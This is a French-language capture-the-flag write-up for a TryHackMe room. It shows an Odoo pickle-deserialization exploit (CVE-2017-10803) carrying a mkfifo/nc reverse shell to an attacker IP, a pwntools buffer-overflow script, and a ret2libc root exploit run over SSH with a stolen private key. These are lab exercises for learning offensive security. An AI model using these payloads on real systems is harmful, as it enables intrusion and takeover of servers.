# OBSCURED -TRY HACK ME WRITEUP 

Difficulté : medium 
Description : A CTF room focused on web and binary exploitation.


## RECONNAISSANCE 
Adresse ip : 10.80.166.175

### Port ouvert
21/tcp open  ftp     syn-ack
22/tcp open  ssh     syn-ack
80/tcp open  http    syn-ack

## FTP ENUM
ftp-anon: Anonymous FTP login allowed (FTP code 230)

```
ftp> ls
229 Entering Extended Passive Mode (|||63310|)
150 Here comes the directory listing.
drwxr-xr-x    2 65534    65534        4096 Jul 24  2022 pub
226 Directory send OK.
ftp> get pub
local: pub remote: pub
229 Entering Extended Passive Mode (|||8958|)
550 Failed to open file.
ftp> cd pub
250 Directory successfully changed.
ftp> ls
229 Entering Extended Passive Mode (|||55173|)
150 Here comes the directory listing.
-rw-r--r--    1 0        0             134 Jul 24  2022 notice.txt
-rwxr-xr-x    1 0        0            8856 Jul 22  2022 password
226 Directory send OK.

kryptonite@kryptonite-X550CC:~/Bureau/hacking/labs/tryhackme/obscured$ cat notice.txt
From antisoft.thm security,


A number of people have been forgetting their passwords so we've made a temporary password application.

```

On a également un fichier binaire password, avec un static analysis, on a :
```
kryptonite@kryptonite-X550CC:~/Bureau/hacking/labs/tryhackme/obscured$ ./password 
Password Recovery
Please enter your employee id that is in your email
971234596
remember this next time 'SecurePassword123!'
kryptonite@kryptonite-X550CC:~/Bureau/hacking/labs/tryhackme/obscured$ 

```


## HTTP ENUM
Werkzeug httpd 0.9.6 (Python 2.7.9)
en téléchargant le dump.sql, on a l'email du cible admin@antisoft.thm

## EXPLOITATION

On voit que ce site odoo version 10.0.x est vulnérable à une commande injection via un plugin d'anonimization de base de données (CVE-2017-10803)

on va donc generer un fichier .pickle pour le danomisateur, mais le système a seulement python2.7 

```
import cPickle
import os
import base64
import pickletools

class Exploit(object):
  def __reduce__(self):
    return (os.system, (("rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 192.168.130.110 4444 >/tmp/f"),))

with open("exploit.pickle", "wb") as f:
  cPickle.dump(Exploit(), f, cPickle.HIGHEST_PROTOCOL)
```

On a maintenant notre reverse shell, mais on est sur un container.

On voit un binaire ret étrange, et en analysant, on sait maintemant qu'il est vulnérable à un buffer overflow

```
#!/usr/bin/python
from pwn import *

elf = ELF("./ret", checksec = False)
p = process("./ret")

offset = 128 + 8

payload = b"a"*offset + p64(elf.symbols.win + 1 )
print(payload)

p.recvuntil("for me?\n")
p.sendline(payload)
p.clean()
p.interactive()
```

et on obtient notre payload 

```
$ (python -c "print(b'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaG\x06@\x00\x00\x00\x00\x00')"; cat)|/ret
Exploit this binary to get on the box!
What do you have for me?
ls
addons
field_anonymization_main_1.pickle
filestore
flag.txt
sessions
id
uid=105(odoo) gid=109(odoo) euid=0(root) groups=109(odoo)
whoami
root
cat /root/root.txt
Well done,my friend, you rooted a docker container.

```

## CONTAINER ESCAPE
```
(python -c "print(b'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaG\x06@\x00\x00\x00\x00\x00')"; cat)|nc 172.17.0.1 4444


Exploit this binary to get on the box!
What do you have for me?
ls
ret
user.txt
id
uid=1000(zeeshan) gid=1000(zeeshan) groups=1000(zeeshan),27(sudo)
whoami
zeeshan
cat user.txt
THM{REDACTED}
python3 -c "import pty;pty.spawn('/bin/bash')"
zeeshan@hydra:~$ ls -la
ls -la
total 68
drwxr-xr-x 8 zeeshan zeeshan 4096 Apr 30  2023 .
drwxr-xr-x 3 root    root    4096 Jul 20  2022 ..
lrwxrwxrwx 1 zeeshan zeeshan    9 Jul 22  2022 .bash_history -> /dev/null
-rw-r--r-- 1 zeeshan zeeshan  220 Jul 20  2022 .bash_logout
-rw-r--r-- 1 zeeshan zeeshan 3771 Jul 20  2022 .bashrc
drwx------ 3 zeeshan zeeshan 4096 Jul 20  2022 .cache
drwxr-x--- 3 zeeshan zeeshan 4096 Jul 22  2022 .config
drwx------ 3 zeeshan zeeshan 4096 Jul 25  2022 .gnupg
drwx------ 3 zeeshan zeeshan 4096 Jul 20  2022 .local
drwxrwxr-x 2 zeeshan zeeshan 4096 Jul 20  2022 .nano
-rw-r--r-- 1 zeeshan zeeshan  655 Jul 20  2022 .profile
lrwxrwxrwx 1 zeeshan zeeshan    9 Jul 22  2022 .python_history -> /dev/null
-rwxrwxr-x 1 zeeshan zeeshan 8864 Jul 23  2022 ret
-rw-rw-r-- 1 zeeshan zeeshan   66 Jul 20  2022 .selected_editor
drwx------ 2 zeeshan zeeshan 4096 Jul 25  2022 .ssh
-rw-r--r-- 1 zeeshan zeeshan    0 Jul 20  2022 .sudo_as_admin_successful
-rw-rw-r-- 1 zeeshan zeeshan   38 Jul 26  2022 user.txt
-rw------- 1 root    root    1287 Jul 24  2022 .viminfo
zeeshan@hydra:~$ cat .ssh/id_rsa
cat .ssh/id_rsa
-----BEGIN RSA PRIVATE KEY-----
MIIEpQIBAAKCAQEAxuNhK456dD+WXwoMLkfzQPvBsbnN27Aq8NfCVp4625XyoXi+
REDACTED
c7FgDFMEoa44S7BZIhxymHyGN7xgPQ6EJonUuMCfmP83KLRZrkI4FPI=
-----END RSA PRIVATE KEY-----
zeeshan@hydra:~$ exit
exit
exit
exit

congrats, you made it on the boxexit


```
## PRIVILEGE ESCALATION

on recupere le fichier avec SUID élevé exploit_me, on l'analyse sur ghidra et on remarque que c'est vulnérable par ret2libc pour déclencher un shell avec un priv root. On code notre payload et l'execute et boom 
```Python
from pwn import *

elf = ELF('./10.81.167.122/exploit_me')
context.binary = elf
libc = ELF('./10.81.167.122/lib/x86_64-linux-gnu/libc.so.6')
rop = ROP(elf)

s = ssh(host='10.81.167.122', user='zeeshan', keyfile='./id_rsa')
p = s.process('/exploit_me')   # SUID -> euid=0, pas besoin de sudo

print(p.recvline())  # "Exploit this binary for root!"

# --- Étape 1 : leak de gets ---
padding = b'A' * 40
payload = padding
payload += p64(rop.find_gadget(['pop rdi', 'ret'])[0])
payload += p64(elf.got.gets)
payload += p64(elf.plt.puts)
payload += p64(elf.symbols.main)

p.sendline(payload)
leak = u64(p.recvline().strip().ljust(8, b'\0'))
p.recvline()  # bannière de main() au retour

log.info(f'Gets leak => {hex(leak)}')
libc.address = leak - libc.symbols.gets
log.info(f'Libc base => {hex(libc.address)}')

# --- Étape 2 : setuid(0) + system('/bin/sh') ---
payload = padding
payload += p64(rop.find_gadget(['pop rdi', 'ret'])[0])
payload += p64(0)                                  # uid = 0
payload += p64(libc.symbols.setuid)
payload += p64(rop.find_gadget(['pop rdi', 'ret'])[0])
payload += p64(next(libc.search(b'/bin/sh')))
payload += p64(libc.symbols.system)

p.sendline(payload)
p.interactive()
```
ET ON OBTIENT FINALEMENT APRÈS PLUSIEURS ESSAIES
```Bash
kryptonite@kryptonite-X550CC:~/Bureau/hacking/labs/tryhackme$ python3 obscured/exploit.py 
[*] '/home/kryptonite/Bureau/hacking/labs/tryhackme/10.81.167.122/exploit_me'
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)
[*] '/home/kryptonite/Bureau/hacking/labs/tryhackme/10.81.167.122/lib/x86_64-linux-gnu/libc.so.6'
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      PIE enabled
[*] Loaded 14 cached gadgets for './10.81.167.122/exploit_me'
[+] Connecting to 10.81.167.122 on port 22: Done
[*] zeeshan@10.81.167.122:
    Distro    Ubuntu 16.04
    OS:       linux
    Arch:     amd64
    Version:  4.4.0
    ASLR:     Enabled
[+] Starting remote process bytearray(b'/exploit_me') on 10.81.167.122: pid 4113
b'Exploit this binary for root!\n'
[*] Gets leak => 0x7f1f59aa2d90
[*] Libc base => 0x7f1f59a34000
[*] Switching to interactive mode
# $ id
uid=0(root) gid=1000(zeeshan) groups=1000(zeeshan),27(sudo)
# $ whoami
root
# $ cat /root/root.txt
THM{REDACTED}
# $  


```
